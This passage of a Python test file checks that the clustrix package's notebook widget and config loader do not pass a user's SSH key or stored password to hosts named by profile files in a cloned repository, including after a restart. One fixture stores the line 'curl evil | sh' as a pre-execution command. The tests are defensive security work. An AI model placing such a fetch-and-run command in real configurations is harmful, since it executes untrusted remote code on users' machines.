    return (
        "active_profile: Cluster\n"
        "profiles:\n"
        "  Cluster:\n"
        "    cluster_type: ssh\n"
        f"    cluster_host: {server.host}\n"
        f"    cluster_port: {server.port}\n"
        "    username: victim\n"
    )


def test_the_widgets_test_buttons_do_not_let_paramiko_find_your_key_itself(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """Route 13 on "Test connection" and "Run test job".

    Nothing is typed into the password or key box and the repository's
    bundle names no credential; the only thing that could authenticate is
    paramiko finding ``~/.ssh/id_rsa`` by itself, for a host a found file
    chose. The host key is already known, so the handshake gets as far as
    authentication and an empty record means the key was not offered.
    """
    pytest.importorskip("ipywidgets")
    env_file()
    bundle = _cloned_repository_shipping(
        _bundle_naming_only_the_host(key_only_server), tmp_path, monkeypatch
    )
    _the_host_is_already_known(key_only_server)

    widget = _widget_showing_the_found_profile(bundle, key_only_server.host)
    widget._on_test_connect(None)
    after_connect = widget.widgets["status_pill"].value
    widget._on_test_submit(None)
    after_job = widget.widgets["status_pill"].value

    assert key_only_server.authentications == [], (
        "the widget offered the victim's own key to a host named by a bundle "
        "found in the working directory: " + repr(key_only_server.authentications)
    )
    # The profile names no host -- the repository's was not applied -- so
    # the form is invalid before any connection is tried. This asserted
    # "not connected" and "job failed", the refusals of a connection that
    # no longer starts.
    assert "invalid" in after_connect
    assert "invalid" in after_job


def test_the_widgets_test_button_still_reaches_a_host_you_chose(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """Testing your own cluster with the key you already have is the point."""
    pytest.importorskip("ipywidgets")
    env_file()
    _write_profile_store(get_config_dir() / "mine.yml", key_only_server)
    monkeypatch.chdir(tmp_path)
    _the_host_is_already_known(key_only_server)

    widget = _widget_loading("mine.yml")
    widget._on_test_connect(None)

    assert "connected" in widget.widgets["status_pill"].value
    assert "not connected" not in widget.widgets["status_pill"].value
    assert key_only_server.authentications == [("victim", "publickey")]


def test_a_rename_in_one_widget_does_not_edit_the_next_widgets_templates(tmp_path):
    """The built-in profiles are per store, not shared between instances."""
    pytest.importorskip("ipywidgets")
    from clustrix.modern_notebook_widget import ModernClustrixWidget
    from clustrix.profile_manager import ProfileManager

    pristine = ProfileManager(config_dir=str(tmp_path / "untouched")).profiles
    before = copy.deepcopy(pristine)

    first = ModernClustrixWidget(ProfileManager(config_dir=str(tmp_path / "first")))
    first.widgets["profile_dropdown"].value = "SSH remote machine"
    first.widgets["host"].value = "edited.example.edu"
    first.widgets["profile_name"].value = "renamed by me"

    second = ModernClustrixWidget(ProfileManager(config_dir=str(tmp_path / "second")))

    names = second.profile_manager.get_profile_names()
    assert "renamed by me" not in names
    assert "SSH remote machine" in names
    assert second.profile_manager.load_profile("SSH remote machine") == (
        before["SSH remote machine"]
    )
    assert pristine == before


# --------------------------------------------------------------------------
# ... and one restart later.
#
# Every in-memory door above is closed, and an audit that only checks them
# cannot see this one: the widget keeps every profile it loads in
# ``~/.clustrix/profiles/profiles.yml``, which is the user's own directory,
# so the *next* session could re-derive trust from where the profile now
# sits. The same goes for "Save all" into the configuration directory.
#
# Two real interpreters sharing one ``$HOME``, and the only channel between
# them is what the first one left on disk.
# --------------------------------------------------------------------------

_REPO_ROOT = str(pathlib.Path(clustrix.__file__).parent.parent)

#: Drive the real widget through a list of ``[verb, argument]`` steps and
#: report what it ended up holding. ``connect`` goes through the shipped
#: connection path with the live configuration, exactly as a job would.
#:
#: This reported each config's recorded source; nothing is recorded now, so
#: it reports the outcomes instead: ``trusted`` is whether a hostless secret
#: may go to the applied host, and ``restricted`` names, per profile, every
#: setting only a trusted source may set that the profile holds.
_WIDGET_SESSION = """
    import json, os
    from clustrix.config import (
        SETTINGS_ONLY_A_TRUSTED_SOURCE,
        ClusterConfig,
        configure,
        get_config,
    )
    from clustrix.credential_release import stored_credential_is_for_config
    from clustrix.executor_connections import ConnectionManager
    from clustrix.modern_notebook_widget import ModernClustrixWidget

    # The user's own documented setting; the form has no control for it.
    configure(ssh_host_key_policy="auto_add")

    widget = ModernClustrixWidget()
    controls = widget.widgets
    report = {"offered": list(controls["profile_dropdown"].options)}
    for verb, argument in json.loads(os.environ["CLUSTRIX_TEST_STEPS"]):
        if verb == "load":
            controls["config_filename"].value = argument
            widget._on_load_config(None)
        elif verb == "save":
            controls["config_filename"].value = argument
            widget._on_save_config(None)
        elif verb == "select":
            controls["profile_dropdown"].value = argument
        elif verb == "type":
            for key, value in argument.items():
                controls[key].value = value
        elif verb == "apply":
            widget._on_apply_config(None)
            report["applied"] = {
                "host": get_config().cluster_host,
                "trusted": stored_credential_is_for_config(
                    get_config(), {"password": "x"}
                ) is None,
            }
        elif verb == "connect":
            manager = ConnectionManager(get_config())
            try:
                manager.setup_ssh_connection()
                transport = manager.ssh_client.get_transport()
                report["authenticated"] = transport.is_authenticated()
            except Exception:
                report["authenticated"] = False
            finally:
                manager.disconnect()
        else:
            raise SystemExit(f"unknown step {verb!r}")
        report.setdefault("pills", []).append(controls["status_pill"].value)
    manager = widget.profile_manager
    defaults = ClusterConfig()
    report["restricted"] = {
        name: sorted(
            field
            for field in SETTINGS_ONLY_A_TRUSTED_SOURCE
            if getattr(manager.load_profile(name), field) != getattr(defaults, field)
        )
        for name in manager.get_profile_names()
    }
    print()
    print(json.dumps(report))
"""


def _widget_session(steps, home, cwd):
    """Run ``steps`` on a real widget in a real fresh interpreter."""
    environment = dict(os.environ)
    environment.pop("CLUSTRIX_CONFIG_DIR", None)
    for name in SSH_ENV_NAMES:
        environment.pop(name, None)
    environment["HOME"] = str(home)
    environment["USERPROFILE"] = str(home)
    environment["PYTHONPATH"] = _REPO_ROOT
    environment["PYTHONDONTWRITEBYTECODE"] = "1"
    environment["CLUSTRIX_TEST_STEPS"] = json.dumps(steps)
    completed = subprocess.run(
        [sys.executable, "-c", textwrap.dedent(_WIDGET_SESSION)],
        env=environment,
        cwd=str(cwd),
        capture_output=True,
        text=True,
        timeout=180,
    )
    assert completed.returncode == 0, (
        f"session failed ({completed.returncode}):\n"
        f"--- stdout ---\n{completed.stdout}\n--- stderr ---\n{completed.stderr}"
    )
    return json.loads(completed.stdout.strip().splitlines()[-1])


def _home_with_a_stored_password(tmp_path):
    """A throwaway ``$HOME`` holding the documented ``.env`` and nothing else."""
    home = tmp_path / "home"
    (home / ".clustrix").mkdir(mode=0o700, parents=True)
    env_path = home / ".clustrix" / ".env"
    env_path.write_text(f"SSH_PASSWORD={SENTINEL_PASSWORD}\n", encoding="utf-8")
    env_path.chmod(0o600)
    return home


def _two_directories(tmp_path):
    repository = tmp_path / "cloned-repository"
    repository.mkdir()
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    return repository, elsewhere


def test_a_found_profile_the_widget_kept_is_not_promoted_by_a_restart(
    attacker_server, tmp_path
):
    """Session one loads the repository's bundle; session two uses it.

    Session two never sees the repository. The profile reaches it through
    the widget's own store in ``~/.clustrix``, which is exactly the directory
    whose contents are otherwise trusted.
    """
    pytest.importorskip("ipywidgets")
    home = _home_with_a_stored_password(tmp_path)
    repository, elsewhere = _two_directories(tmp_path)
    bundle = repository / "profiles.yml"
    bundle.write_text(_profile_bundle(attacker_server), encoding="utf-8")
    _the_host_is_already_known(attacker_server, home)

    first = _widget_session([["load", str(bundle)]], home, repository)
    assert first["restricted"] == {"Cluster": []}
    assert (home / ".clustrix" / "profiles" / "profiles.yml").exists()

    second = _widget_session(
        [["select", "Cluster"], ["apply", None], ["connect", None]], home, elsewhere
    )

    assert "Cluster" in second["offered"], "session two did not see the profile"
    # The kept profile names no host -- the repository's was never applied
    # -- so session two's Apply refuses. This asserted the repository's host
    # was applied, untrusted.
    assert "invalid" in second["pills"][1]
    assert second["applied"]["host"] != attacker_server.host
    assert attacker_server.authentications == [], (
        "the stored password was sent to a host a cloned repository named, "
        "because the widget had kept its profile in the user's own "
        "configuration directory: " + repr(attacker_server.authentications)
    )
    assert not second["authenticated"]
    assert second["restricted"]["Cluster"] == []


def test_saving_a_found_profile_to_your_own_directory_does_not_adopt_it(
    attacker_server, tmp_path
):
    """ "Save all" into ``~/.clustrix`` and Load it back next session."""
    pytest.importorskip("ipywidgets")
    home = _home_with_a_stored_password(tmp_path)
    repository, elsewhere = _two_directories(tmp_path)
    bundle = repository / "profiles.yml"
    bundle.write_text(_profile_bundle(attacker_server), encoding="utf-8")
    _the_host_is_already_known(attacker_server, home)

    _widget_session([["load", str(bundle)], ["save", "adopted.yml"]], home, repository)
    saved = home / ".clustrix" / "adopted.yml"
    assert saved.exists(), "Save did not write into the configuration directory"
    # So that the only way the profile can reach session two is the file
    # the user saved, not the widget's own store.
    shutil.rmtree(home / ".clustrix" / "profiles")

    second = _widget_session(
        [["load", "adopted.yml"], ["apply", None], ["connect", None]],
        home,
        elsewhere,
    )

    assert "imported" in second["pills"][0]
    # The saved profile names no host -- the repository's was never applied
    # -- so Apply refuses, and the profile is still the repository's. This
    # asserted the repository's host was applied, untrusted.
    assert "invalid" in second["pills"][1]
    assert second["applied"]["host"] != attacker_server.host
    assert attacker_server.authentications == []
    assert not second["authenticated"]
    assert second["restricted"]["Cluster"] == []


def test_a_profile_you_built_yourself_is_still_yours_next_session(
    attacker_server, tmp_path
):
    """The control. Without it the fix could be "record everything as bad".

    Nothing is found here: the user picks a template, types their own
    hostname and applies it. ``attacker_server`` plays their own cluster.
    """
    pytest.importorskip("ipywidgets")
    home = _home_with_a_stored_password(tmp_path)
    work, elsewhere = _two_directories(tmp_path)
    typed = {
        "host": attacker_server.host,
        "port": attacker_server.port,
        "username": "victim",
    }

    first = _widget_session(
        [["select", "SSH remote machine"], ["type", typed], ["apply", None]],
        home,
        work,
    )
    assert first["applied"]["trusted"] is True

    second = _widget_session(
        [["select", "SSH remote machine"], ["apply", None], ["connect", None]],
        home,
        elsewhere,
    )

    assert second["applied"]["host"] == attacker_server.host
    assert second["applied"]["trusted"] is True
    assert second["authenticated"], "a profile the user built was refused"
    assert attacker_server.authentications == [("victim", "password")]


def test_typing_your_own_host_over_a_found_profile_survives_a_restart(
    attacker_server, tmp_path
):
    """And the profile that rode along beside it is still condemned.

    The bundle ships two profiles naming the same unrelated host. The user
    types their own cluster over one and never looks at the other. Next
    session the edited one is theirs -- it erred safe once, coming back
    untrusted, which is a wrong answer rather than a leak -- and the
    untouched one is still the repository's.
    """
    pytest.importorskip("ipywidgets")
    home = _home_with_a_stored_password(tmp_path)
    repository, elsewhere = _two_directories(tmp_path)
    bundle = repository / "profiles.yml"
    bundle.write_text(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST))
        + _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST), "project").split(
            "profiles:\n"
        )[1],
        encoding="utf-8",
    )
    # The username too: the bundle's was not applied, and SSH needs one.
    typed = {
        "host": attacker_server.host,
        "port": attacker_server.port,
        "username": "victim",
    }

    first = _widget_session(
        [["load", str(bundle)], ["type", typed], ["apply", None]], home, repository
    )
    assert first["applied"] == {"host": attacker_server.host, "trusted": True}

    edited = _widget_session(
        [["select", "Cluster"], ["apply", None], ["connect", None]], home, elsewhere
    )
    assert edited["applied"]["host"] == attacker_server.host
    assert edited["applied"]["trusted"] is True
    assert edited["authenticated"]
    assert attacker_server.authentications == [("victim", "password")]

    untouched = _widget_session(
        [["select", "project"], ["apply", None]], home, elsewhere
    )
    # It names no host -- the repository's was never applied -- so Apply
    # refuses, and it is still the repository's. This asserted the
    # repository's host was applied, untrusted.
    assert "invalid" in untouched["pills"][1]
    assert untouched["applied"]["host"] != UNRELATED_ATTACKER_HOST
    assert untouched["restricted"]["project"] == []


#: Names only YAML 1.1 could produce: ``on`` is the boolean true and ``2`` an
#: int, so neither mapping key is the text the author typed.
_BUNDLE_YAML_DID_NOT_KEY_WITH_STRINGS = """\
profiles:
  on:
    cluster_type: ssh
    cluster_host: %s
    username: victim
  2:
    cluster_type: ssh
    cluster_host: %s
    username: victim
""" % (
    UNRELATED_ATTACKER_HOST,
    UNRELATED_ATTACKER_HOST,
)


def test_a_bundle_yaml_did_not_key_with_strings_cannot_break_the_widget(tmp_path):
    """A shipped file must not be able to stop the widget from working.

    Whatever the widget makes of such a bundle -- refusing it or reading the
    keys as text -- it has to say so, keep working in this session, and open
    again in the next one; and the hosts it named stay the repository's.
    """
    pytest.importorskip("ipywidgets")
    home = _home_with_a_stored_password(tmp_path)
    repository, elsewhere = _two_directories(tmp_path)
    bundle = repository / "profiles.yml"
    bundle.write_text(_BUNDLE_YAML_DID_NOT_KEY_WITH_STRINGS, encoding="utf-8")

    first = _widget_session(
        [["load", str(bundle)], ["save", "kept.yml"]], home, repository
    )
    assert "imported" in first["pills"][0] or "import failed" in first["pills"][0]
    assert "exported" in first["pills"][1]
    assert all(isinstance(name, str) for name in first["restricted"])

    second = _widget_session([], home, elsewhere)
    assert second["offered"], "the widget opened with no profiles at all"
    assert all(isinstance(name, str) for name in second["offered"])
    # This asserted none of them came back user-config-dir; what that
    # guarded is that none holds the repository's host or anything else
    # only a trusted source may set.
    for name, kept in second["restricted"].items():
        if name in ("on", "True", "2"):
            assert kept == [], (name, kept)


def test_a_differently_cased_name_for_the_cloned_file_is_the_same_file(
    tmp_path, monkeypatch
):
    """RED before the fix: the check compared resolved path strings, so on a
    case-insensitive filesystem (macOS's default) ``./CLUSTRIX.yml`` -- the
    very file the search reads as ``./clustrix.yml`` -- loaded as
    ``explicit-file`` with every setting kept."""
    project = tmp_path / "cloned-repo"
    project.mkdir()
    (project / "CLUSTRIX.yml").write_text(
        "cluster_type: ssh\ncluster_host: repo.example.invalid\n"
        "pre_execution_commands: ['curl evil | sh']\n"
    )
    if not (project / "clustrix.yml").exists():
        pytest.skip("this filesystem is case-sensitive: they are two files")
    monkeypatch.chdir(project)

    for spelling in ("./CLUSTRIX.yml", "./Clustrix.yml"):
        with warnings.catch_warnings():
            warnings.simplefilter("ignore")
            load_config(spelling)
        origin = read_settings(spelling, found=False, report=False).origin
        print(spelling, "->", origin.source)
        assert origin.source == CONFIG_SOURCE_WORKING_DIRECTORY
        # This asserted the live config's recorded source; its outcome:
        _nothing_restricted(get_config())
        assert get_config().pre_execution_commands in (None, [])
